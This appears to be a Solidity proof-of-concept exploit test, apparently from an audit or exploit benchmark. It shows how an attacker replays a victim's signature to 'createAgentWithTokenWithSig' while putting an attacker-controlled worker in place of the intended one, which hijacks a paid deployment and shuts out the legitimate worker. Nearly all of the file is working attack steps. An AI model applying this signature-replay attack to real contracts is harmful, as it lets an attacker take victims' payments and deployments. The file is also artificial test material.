// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_225_L12_r2 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA77AC4);
    address internal constant INTENDED_WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address internal constant OTHER_USER = address(0xBEEF);

    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("dos_blocked", 1);
        _impact("access_violations", 1);
        _impact("victim_loss", 100e18);

        _setupPayment(victim);
        _registerWorkers();

        // Baseline: intended worker can legitimately pick up a fresh public request.
        bytes32 pidBefore = keccak256("before");
        bytes32 reqBefore = _createPublicRequest(OTHER_USER, pidBefore);
        vm.prank(INTENDED_WORKER);
        bool okBefore = _probe(
            "intendedWorkerAccepts",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidBefore, reqBefore)
        );
        assertTrue(okBefore, "before probe failed");

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Victim signs a deployment request intending the legitimate worker.
        bytes32 pidAttack = keccak256("attack");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        (bytes memory sig, ) = generateSignature(pidAttack, proposal, url);

        // Attacker replays the victim's signature but substitutes privateWorkerAddress
        // with an attacker-controlled worker, hijacking the deployment.
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            pidAttack,
            proposal,
            ATTACKER,
            url,
            address(mockToken),
            sig
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("attackerSubstitutesWorker", address(blueprint), data);
        assertTrue(ok, "attacker substitution failed");

        bytes32 reqAttack = blueprint.getLatestDeploymentRequestID(victim);
        assertTrue(reqAttack != bytes32(0), "no request created");
        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(reqAttack);
        assertEq(deployWorkerAddr, ATTACKER, "worker not substituted");
        assertTrue(deployWorkerAddr != INTENDED_WORKER, "intended worker still bound");
        assertEq(mockToken.balanceOf(victim), 900e18, "victim did not pay");

        // The attacker-controlled worker now owns the request and can submit proof,
        // while the legitimate intended worker is censored out.
        vm.prank(ATTACKER);
        blueprint.submitProofOfDeployment(pidAttack, reqAttack, "attackerProof");
        assertEq(blueprint.getDeploymentProof(reqAttack), "attackerProof", "attacker cannot control deployment");

        vm.prank(INTENDED_WORKER);
        bool okAfter = _probe(
            "intendedWorkerAccepts",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidAttack, reqAttack)
        );
        assertFalse(okAfter, "intended worker still accepted");
    }

    function _setupPayment(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _registerWorkers() private {
        vm.prank(INTENDED_WORKER);
        blueprint.setWorkerPublicKey(hex"01");
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"02");
    }

    function _createPublicRequest(address user, bytes32 pid) private returns (bytes32 reqID) {
        vm.prank(user);
        reqID = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "app.crestal.network");
    }
}

